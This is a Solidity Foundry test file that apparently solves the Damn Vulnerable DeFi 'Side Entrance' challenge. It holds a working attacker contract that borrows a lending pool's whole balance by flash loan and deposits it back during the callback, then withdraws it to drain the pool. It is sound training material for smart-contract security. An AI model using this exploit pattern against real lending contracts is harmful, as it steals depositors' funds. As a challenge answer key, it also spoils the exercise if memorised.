// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {SideEntranceLenderPool} from "../../src/side-entrance/SideEntranceLenderPool.sol";

/// @dev Minimal attacker contract used to exploit SideEntranceLenderPool
contract SideEntranceAttacker {
    SideEntranceLenderPool public immutable pool;
    address payable public immutable recovery;
    address public immutable attacker;

    constructor(SideEntranceLenderPool _pool, address payable _recovery) {
        pool = _pool;
        recovery = _recovery;
        attacker = msg.sender;
    }

    /// @notice Entry point called by the player to run the whole exploit
    function attack() external {
        // borrow entire pool balance
        uint256 amount = address(pool).balance;

        // trigger flashLoan: pool will call this contract's execute{value: amount}()
        pool.flashLoan(amount);

        // after flashLoan returns, our balance mapping in the pool has been credited
        // withdraw the funds from the pool to this contract
        pool.withdraw();

        // forward all ETH to recovery address
        (bool sent,) = recovery.call{value: address(this).balance}("");
        require(sent, "transfer failed");
    }

    /// @notice This is the callback the pool uses for the flash loan
    /// pool will call execute{value: amount}() on msg.sender (this contract)
    function execute() external payable {
        // Deposit the received ETH back into the pool so the pool's balance check passes,
        // and we get `balances[this]` credited.
        pool.deposit{value: msg.value}();
    }

    receive() external payable {}
}

contract SideEntranceChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant ETHER_IN_POOL = 1000e18;
    uint256 constant PLAYER_INITIAL_ETH_BALANCE = 1e18;

    SideEntranceLenderPool pool;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);
        pool = new SideEntranceLenderPool();
        pool.deposit{value: ETHER_IN_POOL}();
        vm.deal(player, PLAYER_INITIAL_ETH_BALANCE);
        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public view {
        assertEq(address(pool).balance, ETHER_IN_POOL);
        assertEq(player.balance, PLAYER_INITIAL_ETH_BALANCE);
    }

    /**
     * SOLUTION
     */
    function test_sideEntrance() public checkSolvedByPlayer {
        // Deploy attacker contract as `player`
        SideEntranceAttacker attacker = new SideEntranceAttacker(pool, payable(recovery));

        // Run the attack (this will:
        //  - call pool.flashLoan(amount) -> pool calls attacker.execute{value: amount}()
        //  - execute deposits the loan back to the pool (crediting attacker's balances)
        //  - after flashLoan returns, attacker.withdraw() and forwards funds to recovery)
        attacker.attack();
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        assertEq(address(pool).balance, 0, "Pool still has ETH");
        assertEq(recovery.balance, ETHER_IN_POOL, "Not enough ETH in recovery account");
    }
}
